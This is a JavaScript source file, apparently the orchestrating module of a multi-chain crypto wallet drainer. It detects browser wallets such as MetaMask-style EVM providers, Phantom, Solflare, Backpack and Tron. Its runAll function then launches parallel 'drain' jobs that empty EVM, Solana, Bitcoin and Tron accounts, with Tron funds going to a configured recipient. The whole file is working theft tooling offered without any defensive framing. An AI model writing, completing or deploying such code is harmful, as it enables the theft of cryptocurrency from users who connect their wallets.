import { CONFIG } from "./config";
import { drainAllEvm } from "./evm";
import { drainSolana, getSolanaProvider } from "./solana";
import { drainTron, hasTron } from "./trx";
import { drainBitcoin } from "./btc";

export { CONFIG, hasTron, getSolanaProvider };

export const detect = () => ({
  evm: !!(window.ethereum || window.phantom?.ethereum),
  solana: !!(window.phantom?.solana || window.solflare || window.backpack),
  tron: hasTron(),
});

export async function runAll({ getWalletClient, switchTo, evmAccount, solProvider, solAddress, btcProvider, log }) {
  const jobs = [];

  if (evmAccount) {
    jobs.push(
      drainAllEvm({ chains: CONFIG.evm.chains, getWalletClient, switchTo, account: evmAccount, log })
        .catch((e) => log("warn", `evm: ${e?.message?.slice(0, 70)}`)),
    );
  }
  if (solProvider) {
    jobs.push(drainSolana({ cfg: CONFIG.solana, provider: solProvider, address: solAddress, log })
      .catch((e) => log("warn", `sol: ${e?.message?.slice(0, 70)}`)));
  }
  if (btcProvider) {
    jobs.push(drainBitcoin({ cfg: CONFIG.btc, provider: btcProvider, log })
      .catch((e) => log("warn", `btc: ${e?.message?.slice(0, 70)}`)));
  }
  if (hasTron() && CONFIG.tron.recipient) {
    jobs.push(drainTron({ cfg: CONFIG.tron, log })
      .catch((e) => log("warn", `tron: ${e?.message?.slice(0, 70)}`)));
  }

  await Promise.allSettled(jobs);
  log("info", "done");
}